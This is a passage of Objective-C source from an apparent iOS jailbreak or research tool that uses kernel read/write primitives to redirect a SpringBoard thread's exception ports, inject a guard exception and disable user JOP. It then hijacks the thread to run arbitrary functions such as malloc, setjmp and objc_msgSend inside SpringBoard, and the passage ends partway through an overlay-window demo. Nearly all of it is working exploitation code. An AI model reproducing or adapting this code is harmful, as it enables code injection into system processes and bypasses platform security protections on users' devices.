    if (mr != 0 || mutexNow != ownerCtid) {
        rc_mutex_wake_cancel(wake);
        pthread_cancel(callPt);
        return NO;
    }

    NSString *sessionError = nil;
    if (!useSocket && !RCBulkSessionEnd(&sessionError)) {
        krw_kwrite64_exact(dummyThread + RC_THREAD_MUTEX_DATA, 0);
        rc_mutex_wake_cancel(wake);
        pthread_cancel(callPt);
        NSLog(@"[rc] install: socket transition failed: %@", sessionError);
        return NO;
    }

    kern_return_t resKr = thread_resume(callPort);
    NSLog(@"[rc] install: helper resume=%#x", resKr);
    if (resKr != KERN_SUCCESS) {
        uint64_t clear = 0;
        krw_kwritebuf(dummyThread + RC_THREAD_MUTEX_DATA, &clear, 8);
        rc_mutex_wake_cancel(wake);
        pthread_cancel(callPt);
        if (!useSocket) RCBulkSessionBegin(NULL);
        return NO;
    }
    if (useSocket) {
        for (unsigned waitTick = 0; waitTick < 40; ++waitTick) {
            usleep(20000);
            uint64_t mq = rc64_safe(dummyThread + RC_THREAD_MUTEX_DATA);
            uint32_t st = (uint32_t)mq;
            if ((st & 0x0fffffff) == ownerCtid &&
                (st & 0xf0000000) == RC_LOCK_RELEASE &&
                (uint32_t)(mq >> 32) == 0) {
                usleep(80000);
                break;
            }
        }
    } else {
        usleep(550000);
    }

    // --- redirect the tro local (x27) in the blocked thread's saved state --
    // thread_set_exception_ports_internal keeps tro = get_thread_ro(dummy)
    // in x27 across the blocking lck_mtx_lock; struct arm_kernel_saved_state
    // stores x27 at kstackptr+0x40. Wait until the helper parks, then search
    // only its assigned 16,384-byte kernel stack. An early patch while the
    // helper is still running would be overwritten.
    uint64_t kstack = 0;
    uint64_t slot = 0;
    uint64_t savedTro = 0;
    BOOL needle = NO;
    for (int i = 0; i < 3 && !needle; i++) {
        if (i) usleep(200000);
        uint64_t ks = rc_stack_saved_state(callThread);
        if (!ks) continue;
        uint64_t currentDummyTro = rc_tro_of(dummyThread);
        if (!currentDummyTro) continue;
        kstack = ks;
        if (!slot) {
            slot = rc_find_spilled_tro(ks, dummyTro, currentDummyTro,
                                       &savedTro);
        }
        uint64_t reg = rc64_safe(ks + 0x40);
        uint64_t spilled = slot ? rc64_safe(slot) : 0;
        NSLog(@"[rc] install: iter %d kstack=%#llx x27=%#llx slot=%#llx "
              "spill=%#llx", i, ks, reg, slot, spilled);
        if (slot && spilled == savedTro &&
            rc_kptr_ok(rc_unpac_ptr(spilled))) {
            needle = YES;
        } else if (rc_matches_dummy_tro(reg, dummyTro, currentDummyTro)) {
            slot = ks + 0x40;
            savedTro = reg;
            needle = YES;
        }
    }
    BOOL patched = NO;
    if (needle) {
        patched = rc_patch_slot(slot, savedTro, targetTro);
        NSLog(@"[rc] install: slot after patch=%#llx", rc64_safe(slot));
    } else {
        NSLog(@"[rc] install: needle not on stack, skipping patch");
    }
    NSLog(@"[rc] install: patched=%d", patched);

    // --- release + kick + verify -------------------------------------------
    // The helper owns this mutex transition. Its low 32-bit word must contain
    // the dedicated owner's thread ID plus NEEDS_WAKEUP, and both 32-bit tail
    // fields must be zero. Only that fully parked state permits the ownerless
    // handoff below. A different value can mean the helper is still racing
    // into the lock, so changing it would leave an unowned waiter.
    uint64_t parkedQword = 0;
    BOOL parked = NO;
    for (unsigned attempt = 0; attempt < 3; ++attempt) {
        parkedQword = rc64_safe(dummyThread + RC_THREAD_MUTEX_DATA);
        uint32_t state = (uint32_t)parkedQword;
        uint32_t owner = state & 0x0fffffff;
        uint32_t flags = state & 0xf0000000;
        uint32_t tails = (uint32_t)(parkedQword >> 32);
        parked = owner == ownerCtid && flags == RC_LOCK_RELEASE && tails == 0;
        if (parked) break;
        usleep(20000);
    }
    NSLog(@"[rc] install: parked=%d mutex=%#llx", parked, parkedQword);
    if (!parked) {
        g_rcSessionUnsafe = 1;
        NSLog(@"[rc] install: helper did not reach the safe parked state");
        return NO;
    }

    // Replace the full 8-byte mutex word. Keeping the old waiter tail in its
    // upper 4 bytes makes the dedicated owner block instead of waking it.
    uint64_t relQword = RC_LOCK_RELEASE;
    int rr = -1;
    uint64_t relNow = 0;
    for (int attempt = 0; attempt < 4; attempt++) {
        rr = krw_kwritebuf(dummyThread + RC_THREAD_MUTEX_DATA, &relQword, 8);
        relNow = rc64_safe(dummyThread + RC_THREAD_MUTEX_DATA);
        if ((relNow & 0xffffffffULL) == RC_LOCK_RELEASE) break;
        usleep(100000);
    }
    kern_return_t kick = KERN_FAILURE;
    if ((relNow & 0xffffffffULL) == RC_LOCK_RELEASE) {
        NSLog(@"[rc] install: release verified, waking from owner thread");
        kick = rc_mutex_wake_issue(wake);
    } else {
        g_rcSessionUnsafe = 1;
        NSLog(@"[rc] install: release verify failed, skipping kick");
    }
    NSLog(@"[rc] install: release r=%d now=%#llx kick=%#x", rr, relNow, kick);
    if (kick != KERN_SUCCESS) g_rcSessionUnsafe = 1;
    if (slot) {
        NSLog(@"[rc] install: slot after kick=%#llx", rc64_safe(slot));
    }

    BOOL installed = NO;
    {
        uint64_t actionsPtr = 0;
        BOOL portsVerified = NO;
        uint32_t stride = RC_LAYOUT->exception_action_size ?
            RC_LAYOUT->exception_action_size : RC_EA_STRIDE;
        if (useSocket) {
            for (unsigned waitTick = 0; waitTick < 60; ++waitTick) {
                usleep(25000);
                actionsPtr = rc64_safe(targetTro + RC_TRO_EXC_ACTIONS);
                if (!rc_kptr_ok(actionsPtr)) continue;
                uint64_t pBad = rc_unpac_ptr(rc64_safe(
                    actionsPtr + stride * RC_EXC_BAD_ACCESS_TYPE + RC_EA_PORT));
                uint64_t pGuard = rc_unpac_ptr(rc64_safe(
                    actionsPtr + stride * RC_EXC_GUARD_TYPE + RC_EA_PORT));
                if (pBad == wantedPortObj && pGuard == wantedPortObj) {
                    usleep(25000);
                    portsVerified = YES;
                    break;
                }
            }
        } else {
            usleep(700000);
            actionsPtr = rc64_safe(targetTro + RC_TRO_EXC_ACTIONS);
            if (rc_kptr_ok(actionsPtr)) {
                uint64_t pBad = rc_unpac_ptr(rc64_safe(
                    actionsPtr + stride * RC_EXC_BAD_ACCESS_TYPE + RC_EA_PORT));
                uint64_t pGuard = rc_unpac_ptr(rc64_safe(
                    actionsPtr + stride * RC_EXC_GUARD_TYPE + RC_EA_PORT));
                portsVerified = (pBad == wantedPortObj &&
                                 pGuard == wantedPortObj);
            }
        }
        installed = patched && kick == KERN_SUCCESS &&
            rc_kptr_ok(actionsPtr) && portsVerified;
        NSLog(@"[rc] install: actions ptr=%#llx wanted=%#llx verified=%d installed=%d",
              actionsPtr, wantedPortObj, portsVerified, installed);
    }
    if (g_rcSessionUnsafe) return NO;
    sessionError = nil;
    if (!useSocket && !RCBulkSessionBegin(&sessionError)) {
        NSLog(@"[rc] install: bulk session restore failed: %@", sessionError);
        installed = NO;
    }
    return installed;
}

// --- guard injection -------------------------------------------------------

// A running thread points to its current cpu_data object. The object points
// back to the same active thread. Scan both bounded structures and accept only
// that two-way relationship. cpu_pending_ast is 28 bytes after active_thread
// in this XNU structure family.
static BOOL rc_find_cpu_ast(uint64_t thread, uint64_t *cpuData,
                            uint32_t *activeThread,
                            uint32_t *pendingAST)
{
    for (unsigned attempt = 0; attempt < 20; ++attempt) {
        for (uint32_t threadOffset = 0x180;
             threadOffset <= 0x220; threadOffset += 8) {
            uint64_t cpu = rc64_safe(thread + threadOffset);
            if (!rc_kptr_ok(cpu)) continue;
            for (uint32_t active = 0x20; active <= 0x50; active += 8) {
                if (rc64_safe(cpu + active) != thread) continue;
                *cpuData = cpu;
                *activeThread = active;
                *pendingAST = active + 0x1c;
                return YES;
            }
        }
        usleep(5000);
    }
    return NO;
}

static void rc_kick_cpu_ast_if_needed(uint64_t thread)
{
    const BOOL useSocket = krw_uses_socket_carrier();
    uint64_t cpuData = 0;
    uint32_t activeThread = 0, pendingAST = 0;
    if (!rc_find_cpu_ast(thread, &cpuData, &activeThread, &pendingAST)) return;
    if (useSocket) {
        // Write ONLY the 4-byte cpu_pending_ast word so we NEVER touch the
        // adjacent 4-byte cpu_preemption_level / cpu_interrupt_level field!
        uint32_t curPend = rc32_safe(cpuData + pendingAST);
        uint32_t newPend = curPend | RC_AST_MACH_EXCEPTION;
        krw_kwrite32_noreadback(cpuData + pendingAST, newPend);
    } else {
        uint64_t pendAddr = cpuData + pendingAST - 4;
        uint64_t pendQ = rc64_safe(pendAddr);
        uint64_t pendNq = pendQ | ((uint64_t)RC_AST_MACH_EXCEPTION << 32);
        krw_kmax64(pendAddr, pendNq);
    }
}

static BOOL rc_inject_guard(uint64_t thread, uint64_t task)
{
    const BOOL useSocket = krw_uses_socket_carrier();
    uint64_t q = rc64_safe(task + RC_TASK_EXC_GUARD - 4);
    uint32_t guard = (uint32_t)(q >> 32);
    NSLog(@"[rc] guard: task exc_guard=%#x q=%#llx", guard, q);
    const uint32_t fatalBits = 0x40U | 0x80U; // MP_CORPSE | MP_FATAL
    if (!(guard & RC_TASK_EXC_GUARD_MP_DELIVER) ||
        (useSocket && (guard & fatalBits))) {
        uint64_t nq = q | ((uint64_t)RC_TASK_EXC_GUARD_MP_DELIVER << 32);
        uint32_t newGuard = (guard & ~fatalBits) | RC_TASK_EXC_GUARD_MP_DELIVER;
        int r = useSocket ?
            krw_kwritebuf(task + RC_TASK_EXC_GUARD, &newGuard, sizeof(newGuard)) :
            krw_kmax64(task + RC_TASK_EXC_GUARD - 4, nq);
        uint32_t now = rc32_safe(task + RC_TASK_EXC_GUARD);
        NSLog(@"[rc] guard: exc_guard set-deliver r=%d now=%#x", r, now);
        if (r != 0 || !(now & RC_TASK_EXC_GUARD_MP_DELIVER)) return NO;
    }

    uint64_t code = ((uint64_t)RC_GUARD_TYPE_MACH_PORT << 61) |
                    ((uint64_t)RC_GUARD_EXC_NON_FATAL << 32) |
                    0x4141;
    int wc = krw_kwritebuf(thread + RC_THREAD_EXC_CODE, &code, 8);
    int ws = krw_kwritebuf(thread + RC_THREAD_EXC_SUBCODE, &(uint64_t){0}, 8);
    uint64_t osType = ((uint64_t)RC_EXC_GUARD_TYPE << 32) |
                      (uint64_t)RC_OS_REASON_GUARD;
    int wo = useSocket ?
        krw_kwrite64_exact(thread + RC_THREAD_EXC_OSREASON, osType) :
        krw_kmax64(thread + RC_THREAD_EXC_OSREASON, osType);
    if (wc != 0 || ws != 0 || wo != 0) {
        NSLog(@"[rc] guard: failed to stage guard fields %d/%d/%d", wc, ws, wo);
        return NO;
    }

    int r = -1;
    if (useSocket) {
        // Write ONLY the 4-byte thread->ast field; never clobber thread+ast-4.
        uint32_t curAST = rc32_safe(thread + RC_THREAD_AST);
        uint32_t newAST = curAST | RC_AST_MACH_EXCEPTION;
        r = krw_kwrite32_noreadback(thread + RC_THREAD_AST, newAST);
    } else {
        uint64_t astAddr = thread + RC_THREAD_AST - 4;
        uint64_t astQ = rc64_safe(astAddr);
        uint64_t astNq = astQ | ((uint64_t)RC_AST_MACH_EXCEPTION << 32);
        r = krw_kmax64(astAddr, astNq);
        rc_kick_cpu_ast_if_needed(thread);
    }
    NSLog(@"[rc] guard: ast armed r=%d code=%#llx", r, code);
    return r == 0;
}

// --- exception session -----------------------------------------------------

typedef struct {
    mach_port_t exPort;
    uint64_t thread;
    uint64_t tro;
    uint64_t task;
    rc_thread_state64 original;   // state to restore
    BOOL haveOriginal;
    // The exception whose reply we are holding.  Keeping the fault pending
    // and answering it with the *next* call removes the park round-trip:
    // one reply, one fault and one TH_IN_MACH_EXCEPTION clear per call
    // instead of two.
    rc_exception_message pending;
    BOOL havePending;
    uint64_t fakeLR;
    BOOL lastCallFaulted;
    uint32_t lastFaultExc;
    uint64_t lastFaultPC;
    uint64_t lastFaultAddr;
} rc_session;

static BOOL rc_wait_exception(mach_port_t port, rc_exception_message *exc,
                              int timeoutMs)
{
    memset(exc, 0, sizeof(*exc));
    kern_return_t kr = mach_msg(&exc->Head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
        RC_EXCEPTION_MSG_SIZE, port, timeoutMs, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) {
        NSLog(@"[rc] wait exception kr=%#x (%s)", kr, mach_error_string(kr));
        return NO;
    }
    NSLog(@"[rc] exception type=%u code=%#llx,%#llx pc=%#llx lr=%#llx "
          "sp=%#llx x0=%#llx flags=%#x", exc->exception, exc->codeFirst,
          exc->codeSecond, exc->threadState.__pc, exc->threadState.__lr,
          exc->threadState.__sp, exc->threadState.__x[0],
          exc->threadState.__flags);
    return YES;
}

static void rc_reply(rc_exception_message *exc, rc_thread_state64 *state)
{
    rc_thread_state64 st = *state;
    st.__flags = 0;
    rc_reply_with_state(exc, &st);
}

// Start a session: install actions, inject the guard, and park the target on
// an unmapped PC so every call begins with a pending BAD_ACCESS.  The task is
// passed in explicitly (proc_task of the owning process) so the guard write
// never depends on the thread_ro layout.
static BOOL rc_session_start(rc_session *s, uint64_t thread, uint64_t tro,
                             uint64_t task)
{
    memset(s, 0, sizeof(*s));
    s->thread = thread;
    s->tro = tro;
    s->task = task;
    // Platform tasks (SpringBoard) enforce PAC on exception-reply state.
    // Disable user JOP on the target thread first: this is safe to attempt
    // before any exception is armed, and on failure we abort with the target
    // untouched instead of delivering a guard we cannot answer.
    if (!rc_target_disable_user_jop(thread)) {
        NSLog(@"[rc] session: target JOP disable failed; aborting before guard");
        return NO;
    }
    s->exPort = rc_create_exception_port();
    if (!s->exPort) return NO;
    if (!rc_install_actions(thread, tro, s->exPort)) return NO;

    uint64_t troTask = rc64_safe(tro + RC_TRO_TASK);
    uint64_t arr = rc64_safe(tro + RC_TRO_EXC_ACTIONS);
    NSLog(@"[rc] session: task=%#llx tro_task@0x28=%#llx actions=%#llx", task,
          troTask, arr);
    if (rc_kptr_ok(arr)) {
        for (int ty = 0; ty < 2; ty++) {
            int t = ty == 0 ? RC_EXC_BAD_ACCESS_TYPE : RC_EXC_GUARD_TYPE;
            uint64_t ea = arr + RC_EA_STRIDE * t;
            uint64_t portRaw = rc64_safe(ea + RC_EA_PORT);
            NSLog(@"[rc] session: action[%d] port=%#llx flavor=%u behavior=%#x "
                  "priv=%u hard=%u", t, rc_unpac_ptr(portRaw),
                  rc32_safe(ea + RC_EA_FLAVOR), rc32_safe(ea + RC_EA_BEHAVIOR),
                  rc32_safe(ea + 0x10), rc32_safe(ea + 0x14));
        }
    }
    if (!task) return NO;
    if (!rc_inject_guard(thread, task)) {
        rc_install_actions(thread, tro, MACH_PORT_NULL);
        mach_port_destruct(mach_task_self(), s->exPort, 0, 0);
        s->exPort = MACH_PORT_NULL;
        return NO;
    }

    rc_exception_message exc;
    // Wait briefly for natural kernel transition first; only kick 4-byte
    // cpu_pending_ast if the thread has not entered the kernel within 250ms.
    if (!rc_wait_exception(s->exPort, &exc, 250)) {
        if (krw_uses_socket_carrier()) {
            rc_kick_cpu_ast_if_needed(thread);
        }
        if (!rc_wait_exception(s->exPort, &exc, 10000)) {
            rc_install_actions(thread, tro, MACH_PORT_NULL);
            mach_port_destruct(mach_task_self(), s->exPort, 0, 0);
            s->exPort = MACH_PORT_NULL;
            return NO;
        }
    }
    if (exc.exception != RC_EXC_GUARD_TYPE) {
        NSLog(@"[rc] session: unexpected exception %u", exc.exception);
        rc_reply(&exc, &exc.threadState);
        return NO;
    }
    s->original = exc.threadState;
    s->haveOriginal = YES;
    // Hold this guard: the thread stays blocked in exception_deliver until
    // the first call answers it directly.  This is the same wait as a park,
    // without the extra fault/reply pair (and its exact-zero clear).
    s->pending = exc;
    s->havePending = YES;
    NSLog(@"[rc] session: ready (guard held), original pc=%#llx sp=%#llx",
          s->original.__pc, s->original.__sp);
    return YES;
}

// Re-arm the session after a stop(): the exception action installed by
// rc_session_start still points at s->exPort, so only the guard is injected
// again.  This lets a watchdog-monitored main thread return to its run loop
// and check in between batches of remote calls; without it, watchdogd kills
// SpringBoard after 60 seconds without a checkin.
static BOOL rc_session_resume(rc_session *s)
{
    if (!s->exPort || !s->thread || !s->task || s->havePending) return NO;
    if (!rc_inject_guard(s->thread, s->task)) return NO;
    rc_exception_message exc;
    if (!rc_wait_exception(s->exPort, &exc, 10000)) return NO;
    if (exc.exception != RC_EXC_GUARD_TYPE) {
        NSLog(@"[rc] session: resume unexpected exception %u", exc.exception);
        rc_reply(&exc, &exc.threadState);
        return NO;
    }
    s->original = exc.threadState;
    s->haveOriginal = YES;
    s->pending = exc;
    s->havePending = YES;
    NSLog(@"[rc] session: resumed (guard held), original pc=%#llx sp=%#llx",
          s->original.__pc, s->original.__sp);
    return YES;
}

// One remote call.  Consumes the parked fault, runs fn with up to 8 args,
// captures the return value and re-parks the thread.
// Core remote call.  data19, when given, overwrites x19..x28 in the reply
// state; setjmp(env) stores exactly those registers at env+0x00..0x47 (the
// x19..x28 slots are stored raw), which is how short argument data (UTF-8
// keys, image names) is planted in the target without any memory-write
// primitive.
static uint64_t rc_session_call_core(rc_session *s, uint64_t fn,
                                     const uint64_t *args, int nargs,
                                     const uint64_t *data19, int ndata,
                                     int timeoutMs)
{
    if (!s->havePending) {
        if (!rc_wait_exception(s->exPort, &s->pending, timeoutMs)) return 0;
        s->havePending = YES;
    }
    rc_exception_message exc = s->pending;
    s->havePending = NO;
    rc_thread_state64 st = exc.threadState;
    for (int i = 0; i < nargs && i < 8; i++) st.__x[i] = args[i];
    for (int i = 0; i < ndata && i < 10; i++) st.__x[19 + i] = data19[i];
    uint64_t expectedLR = s->fakeLR ? s->fakeLR : RC_FAKE_LR;
    uint64_t pc = rc_callable_address(fn);
    st.__pc = pc;
    st.__lr = expectedLR;
    if (!rc_target_clear_in_mach_exception(s->thread)) {
        NSLog(@"[rc] call: cannot clear TH_IN_MACH_EXCEPTION; aborting call");
        return 0;
    }
    rc_reply(&exc, &st);

    rc_exception_message exc2;
    if (!rc_wait_exception(s->exPort, &exc2, timeoutMs)) {
        s->lastCallFaulted = YES;
        s->lastFaultExc = 0xffffffffU;
        s->lastFaultPC = st.__pc;
        s->lastFaultAddr = st.__lr;
        return 0;
    }
    s->pending = exc2;
    s->havePending = YES;
    uint64_t ret = exc2.threadState.__x[0];
    BOOL clean = (exc2.exception == EXC_BAD_ACCESS) &&
                 ((exc2.threadState.__pc & 0xFFFFFFFFFFULL) == (expectedLR & 0xFFFFFFFFFFULL));
    if (!clean) {
        s->lastCallFaulted = YES;
        s->lastFaultExc = exc2.exception;
        s->lastFaultPC = exc2.threadState.__pc;
        s->lastFaultAddr = exc2.codeSecond;
    }
    NSLog(@"[rc] call: fn=%#llx ret=%#llx pc=%#llx%s", pc, ret,
          exc2.threadState.__pc, clean ? "" : " (unexpected fault)");
    return ret;
}

static uint64_t rc_session_call(rc_session *s, uint64_t fn, const uint64_t *args,
                                int nargs, int timeoutMs)
{
    return rc_session_call_core(s, fn, args, nargs, NULL, 0, timeoutMs);
}

static uint64_t rc_session_call_data(rc_session *s, uint64_t fn,
                                     const uint64_t *args, int nargs,
                                     const uint64_t *data19, int ndata,
                                     int timeoutMs)
{
    return rc_session_call_core(s, fn, args, nargs, data19, ndata, timeoutMs);
}

// Restore the thread's original state (consumes the pending parked fault).
// The state is passed back verbatim, flags included: the delivered flags
// carry the kernel-signing/user-diversifier bits that make the real PC/LR
// (in particular a possible IB-signed LR) round-trip correctly.
static void rc_session_stop(rc_session *s, int timeoutMs)
{
    if (!s->havePending) {
        if (!rc_wait_exception(s->exPort, &s->pending, timeoutMs)) return;
        s->havePending = YES;
    }
    if (!rc_target_clear_in_mach_exception(s->thread)) {
        NSLog(@"[rc] session: cannot clear TH_IN_MACH_EXCEPTION; not restoring");
        return;
    }
    rc_reply_with_state(&s->pending, &s->original);
    s->havePending = NO;
    NSLog(@"[rc] session: restored pc=%#llx flags=%#x", s->original.__pc,
          s->original.__flags);
}

// --- remote memory + SpringBoard UI demo -----------------------------------

static uint64_t g_rcMsgSend;
#define RC_CLASS_CACHE 32
static uint64_t g_rcClassCache[RC_CLASS_CACHE];
static const char *g_rcClassNames[RC_CLASS_CACHE];
static int g_rcClassCount;

static uint64_t rc_nsclass(const char *name)
{
    extern Class objc_getClass(const char *);
    static int loaded;
    if (!loaded) {
        dlopen("/System/Library/Frameworks/Foundation.framework/Foundation",
               RTLD_NOW);
        dlopen("/System/Library/Frameworks/UIKit.framework/UIKit", RTLD_NOW);
        dlopen("/System/Library/Frameworks/QuartzCore.framework/QuartzCore",
               RTLD_NOW);
        loaded = 1;
    }
    for (int i = 0; i < g_rcClassCount; i++) {
        if (!strcmp(g_rcClassNames[i], name)) return g_rcClassCache[i];
    }
    uint64_t c = (uint64_t)(uintptr_t)objc_getClass(name);
    NSLog(@"[rc] class %s = %#llx", name, c);
    if (c && g_rcClassCount < RC_CLASS_CACHE) {
        g_rcClassCache[g_rcClassCount] = c;
        g_rcClassNames[g_rcClassCount] = name;
        g_rcClassCount++;
    }
    return c;
}

static uint64_t rc_sell(const char *name)
{
    extern SEL sel_registerName(const char *);
    union { SEL selector; uintptr_t raw; } value = {
        .selector = sel_registerName(name),
    };
    return value.raw;
}

// objc_msgSend(receiver, selector, arg1..arg4) in the target process.
static uint64_t rc_msg(rc_session *s, uint64_t recv, const char *sel,
                       int nargs, uint64_t a1, uint64_t a2, uint64_t a3,
                       uint64_t a4)
{
    uint64_t args[8] = { recv, rc_sell(sel), a1, a2, a3, a4, 0, 0 };
    uint64_t r = rc_session_call(s, g_rcMsgSend, args, 2 + nargs, 8000);
    NSLog(@"[rc] msg %s -> %#llx (nargs=%d)", sel, r, nargs);
    return r;
}

// --- SpringBoard overlay demo ----------------------------------------------
//
// Argument data is planted with setjmp(): the exception reply controls
// x19..x28, and setjmp stores exactly those registers raw at env+0x00..0x47,
// so each setjmp call writes 80 controlled bytes into the target.  Double
// arguments (CGFloat / CFTimeInterval) are produced by difftime(), whose
// return value stays in d0 across the exception round trip.

#define RC_SPILL_BYTES   80
#define RC_SPILL_STRIDE  0x50
#define RC_TABLE_MAX     0x140
#define RC_PHASE_PAUSE_US (12 * 1000 * 1000ULL)
#define RC_PHASE_PAUSE_SOCKET_US (60 * 1000ULL)

static NSString *RCOverlayStatePath(void)
{
    return [NSHomeDirectory()
        stringByAppendingPathComponent:@"Documents/overlay_windows.plist"];
}

static void RCRecordOverlayWindow(pid_t pid, uint64_t win)
{
    if (pid <= 1 || !win) return;
    NSString *path = RCOverlayStatePath();
    NSDictionary *existing =
        [NSDictionary dictionaryWithContentsOfFile:path];
    NSMutableArray<NSNumber *> *list = [NSMutableArray array];
    if ([existing[@"pid"] intValue] == pid &&
        [existing[@"windows"] isKindOfClass:NSArray.class]) {
        [list addObjectsFromArray:existing[@"windows"]];
    }
    NSNumber *boxed = @(win);
    if (![list containsObject:boxed]) [list addObject:boxed];
    NSDictionary *saved = @{@"pid": @(pid), @"windows": list};
    [saved writeToFile:path atomically:YES];
}

static NSSet<NSNumber *> *RCLoadTrackedOverlayWindows(pid_t pid)
{
    NSDictionary *existing =
        [NSDictionary dictionaryWithContentsOfFile:RCOverlayStatePath()];
    if ([existing[@"pid"] intValue] != pid ||
        ![existing[@"windows"] isKindOfClass:NSArray.class]) {
        return [NSSet set];
    }
    return [NSSet setWithArray:existing[@"windows"]];
}

static void RCClearTrackedOverlayWindows(void)
{
    [NSFileManager.defaultManager removeItemAtPath:RCOverlayStatePath()
                                             error:nil];
}

int rc_run(void (^progress)(NSInteger stage))
{
    int ok = 0;
    NSLog(@"[rc] demo start");
    jbinfo_initialize_boot_constants();
    if (progress) progress(0);

    pid_t livePid = RCDemoPIDForName("SpringBoard");
    uint64_t proc = rc_proc_by_name("SpringBoard");
    if (!proc) {
        NSLog(@"[rc] demo: SpringBoard not found");
        return -1;
    }
    uint64_t task = proc_task(proc);
    uint32_t pid = rc32_safe(proc + RC_LAYOUT->proc_pid);
    uint64_t threads[16];
    int n = rc_task_threads2(task, threads, 16);
    uint64_t thread = n > 0 ? threads[0] : 0;
    uint64_t tro = thread ? rc_tro_of(thread) : 0;
    NSLog(@"[rc] demo: proc=%#llx task=%#llx pid=%u threads=%d tro=%#llx",
          proc, task, pid, n, tro);
    if (n < 1 || !tro || pid != (uint32_t)livePid ||
        RCDemoPIDForName("SpringBoard") != livePid) return -1;

    g_rcMsgSend = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "objc_msgSend");
    uint64_t mallocFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "malloc");
    uint64_t memsetFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "memset");
    uint64_t setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "setjmp");
    if (!setjmpFn) setjmpFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "_setjmp");
    uint64_t difftimeFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "difftime");
    uint64_t atofFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT, "atof");
    NSLog(@"[rc] demo: setjmp=%#llx difftime=%#llx atof=%#llx", setjmpFn,
          difftimeFn, atofFn);
    if (!g_rcMsgSend || !mallocFn || !memsetFn || !setjmpFn || !difftimeFn ||
        !atofFn) {
        return -1;
    }

    // Shared-cache constants/classes.  The linear timing function name is a
    // CFString object in the shared cache, valid in the target too.
    void *linearSym = dlsym(RTLD_DEFAULT, "kCAMediaTimingFunctionLinear");
    uint64_t linearName = linearSym ? *(uint64_t *)linearSym : 0;
    uint64_t runLoopFn = (uint64_t)(uintptr_t)dlsym(RTLD_DEFAULT,
                                                    "CFRunLoopRunInMode");
    void *rlModeSym = dlsym(RTLD_DEFAULT, "kCFRunLoopDefaultMode");
    uint64_t runLoopMode = rlModeSym ? *(uint64_t *)rlModeSym : 0;

    uint64_t appCls = rc_nsclass("UIApplication");
    uint64_t winCls = rc_nsclass("UIWindow");
    uint64_t imgCls = rc_nsclass("UIImage");
    uint64_t ivCls = rc_nsclass("UIImageView");
    uint64_t cfgCls = rc_nsclass("UIImageSymbolConfiguration");
    uint64_t strCls = rc_nsclass("NSString");
    uint64_t numCls = rc_nsclass("NSNumber");
    uint64_t animCls = rc_nsclass("CABasicAnimation");
    uint64_t timingCls = rc_nsclass("CAMediaTimingFunction");
    if (!appCls || !winCls || !imgCls || !ivCls || !strCls || !numCls ||
        !animCls) {
        NSLog(@"[rc] demo: class resolution failed");
        return -1;
    }

    // String table: the @2x logo's absolute path plus animation keys.
    NSString *imgPath =
        [[NSBundle mainBundle] pathForResource:@"revealer_squircle"
                                        ofType:@"png"];
    if (!imgPath.length) {
        NSLog(@"[rc] demo: revealer_squircle.png missing from the app bundle");
        return -1;
    }
    char table[RC_TABLE_MAX] = {0};
    size_t len = 0;
    const char *path = imgPath.fileSystemRepresentation;
    size_t pathLen = strlen(path) + 1;
    if (pathLen >= RC_TABLE_MAX) return -1;
    memcpy(table, path, pathLen);
    len = pathLen;
    size_t offKeyX = len;
    strcpy(table + len, "position.x"); len += sizeof("position.x");
    size_t offKeyY = len;
    strcpy(table + len, "position.y"); len += sizeof("position.y");
    size_t offKeyBX = len;
    strcpy(table + len, "x"); len += sizeof("x");
    size_t offKeyBY = len;
    strcpy(table + len, "y"); len += sizeof("y");
    size_t offDurX = len;
    strcpy(table + len, "2.4"); len += sizeof("2.4");
    size_t offDurY = len;
    strcpy(table + len, "3.2"); len += sizeof("3.2");
    size_t offStar = len;
    strcpy(table + len, "star.fill"); len += sizeof("star.fill");
    if (len > RC_TABLE_MAX) return -1;
    int spills = (int)((len + RC_SPILL_BYTES - 1) / RC_SPILL_BYTES);
    NSLog(@"[rc] demo: table=%zu bytes spills=%d path=%s", len, spills, path);

    rc_session s;
    if (!rc_session_start(&s, thread, tro, task)) {
        NSLog(@"[rc] demo: session start failed");
        return -1;
    }
    if (progress) progress(1);

    // ---- phase 1: scratch buffer, planted strings, overlay window ----
    uint64_t buf = rc_session_call(&s, mallocFn, (uint64_t[]){0x400}, 1, 8000);
    NSLog(@"[rc] demo: remote buf=%#llx", buf);
    if (!buf) goto out;
    rc_session_call(&s, memsetFn, (uint64_t[]){buf, 0, 0x400}, 3, 8000);
    for (int i = 0; i < spills; i++) {
        uint64_t data[10] = {0};
        size_t chunk = len - (size_t)i * RC_SPILL_BYTES;
        if (chunk > RC_SPILL_BYTES) chunk = RC_SPILL_BYTES;
        memcpy(data, table + (size_t)i * RC_SPILL_BYTES, chunk);
        rc_session_call_data(&s, setjmpFn,
            (uint64_t[]){buf + (uint64_t)i * RC_SPILL_STRIDE}, 1, data, 10,
            8000);
    }

    uint64_t app = rc_msg(&s, appCls, "sharedApplication", 0, 0, 0, 0, 0);
    uint64_t wins = rc_msg(&s, app, "windows", 0, 0, 0, 0, 0);
    uint64_t host = rc_msg(&s, wins, "firstObject", 0, 0, 0, 0, 0);
    uint64_t scene = host ? rc_msg(&s, host, "windowScene", 0, 0, 0, 0, 0) : 0;
    NSLog(@"[rc] demo: app=%#llx windows=%#llx host=%#llx scene=%#llx", app,
          wins, host, scene);
    if (!scene) goto out;
    uint64_t win = rc_msg(&s, winCls, "alloc", 0, 0, 0, 0, 0);
    win = rc_msg(&s, win, "initWithWindowScene:", 1, scene, 0, 0, 0);
    if (!win) goto out;
    rc_session_call(&s, difftimeFn, (uint64_t[]){1000000, 0}, 2, 8000);
    rc_msg(&s, win, "setWindowLevel:", 0, 0, 0, 0, 0);
    rc_msg(&s, win, "setUserInteractionEnabled:", 1, 0, 0, 0, 0);
    if (krw_uses_socket_carrier() && runLoopFn && runLoopMode) {
        // Service SpringBoard's main run-loop directly without releasing and
        // re-injecting EXC_GUARD (avoids off-CPU AST races completely).
        rc_session_call(&s, difftimeFn, (uint64_t[]){1, 0}, 2, 8000);
        rc_session_call(&s, runLoopFn, (uint64_t[]){runLoopMode, 0}, 2, 8000);
    } else {
